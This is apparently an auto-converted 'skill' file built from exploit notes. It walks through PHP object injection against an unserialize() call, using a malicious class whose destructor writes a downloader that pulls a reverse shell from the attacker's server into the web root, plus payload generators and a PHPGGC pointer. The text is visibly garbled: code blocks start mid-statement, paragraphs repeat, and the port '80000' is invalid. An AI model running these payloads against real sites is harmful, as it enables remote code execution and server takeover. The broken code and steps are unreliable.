---
id: challenge-php-object-injection-ddd39b
name: php object injection
description: Below is an example of an index.php in PHP web application. This code adds a text file named example.txt, that contains "Hello World" strings, into the web root directory. If the "data" parameter (/?data=...) is given, this value will be unserialized by unserialize() method. In short, we can inject the serialized malicious code to the value of the data parameter. Then access to https://example.com/?data= then our arbitrary code will be executed. For example,
category: pwn
triggers: [php object injection, general, unknown, php, object, injection]
tools: [wget, python, strings, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-bc88aa6fec31
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# php object injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-bc88aa6fec31.json` (`TECH-8CC09861DC6E4637`)
**Source validation:** `imported`

## When to use

- php object injection
- general
- Unknown

## Steps

### 1. Investigation

Below is an example of an index.php in PHP web application. This code adds a text file named example.txt, that contains "Hello World" strings, into the web root directory. If the "data" parameter (/?data=...) is given, this value will be unserialized by unserialize() method. In short, we can inject the serialized malicious code to the value of the data parameter. Then access to https://example.com/?data= then our arbitrary code will be executed. For example,

```bash
file,$this->msg,FILE_APPEND);
    }
}

$data = unserialize($_GET['data']);

// Some code ...

?>
```

### 2. Investigation (command 2)

Below is an example of an index.php in PHP web application. This code adds a text file named example.txt, that contains "Hello World" strings, into the web root directory. If the "data" parameter (/?data=...) is given, this value will be unserialized by unserialize() method. In short, we can inject the serialized malicious code to the value of the data parameter. Then access to https://example.com/?data= then our arbitrary code will be executed. For example,

```bash
http://example.com/?data=O:8:"Example":1:{s:10:"msg";s:15:"";}
```

### 3. 1. Generate a Serialized Malicious Object

Create a malicious “Example” class contains destruct() method in PHP. This script add the “download.php”, which downloads a PHP reverse shell script, into the web root directory. Then prints the URL encoded serialized “Example” class. Replace with your local ip address. Then generate a deserialized data. Copy the output data.

```bash
:8000/shell.php -O shell.php'); ?>";

    public function SomeFunc() {
        // Some code ...
    }

    public function __destruct() {
        file_put_contents(__DIR__ . '/' . $this->file,$this->msg,FILE_APPEND);
    }

}

print urlencode(serialize(new Example));
?>
```

**Expected:** output data.

### 4. 1. Generate a Serialized Malicious Object (command 2)

Create a malicious “Example” class contains destruct() method in PHP. This script add the “download.php”, which downloads a PHP reverse shell script, into the web root directory. Then prints the URL encoded serialized “Example” class. Replace with your local ip address. Then generate a deserialized data. Copy the output data.

```bash
php generate.php
```

**Expected:** output data.

### 5. 2. Download a Reverse Shell Script.

In local machine, start local web server where the PHP reverse shell script located. Now access to https://example.com/?data=. By this, our PHP reverse shell script is download to the target web root (e.g. https://example.com/shell.php).

```bash
python3 -m http.server 80000
```

**Expected:** http://example.com/?data=O:8:"Example":1:{s:10:"msg";s:15:"";}

### 6. Exploitation 2

First off, prepare the reverse shell script (shell.php) in local machine and start web server. Then create a maliciou payload as follow. Now run it in terminal. Copy the output and paste it to where the payload affects.

```bash
imgPath, "w");
        fwrite($f, file_get_contents($tmp));
        fclose($f);
    }
}

$payload = base64_encode(serialize(new Example));
echo $payload;
?>
```

**Expected:** output and paste it to where the payload affects.

### 7. Exploitation 2 (command 2)

First off, prepare the reverse shell script (shell.php) in local machine and start web server. Then create a maliciou payload as follow. Now run it in terminal. Copy the output and paste it to where the payload affects.

```bash
php payload.php
```

**Expected:** output and paste it to where the payload affects.

### 8. Automation

PHPGGC is a library of PHP unserialize() payloads along with a tool to generate them.

```bash
# List all gadeget chains
phpggc -l
```

## Placeholders to review

`FILE_APPEND`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
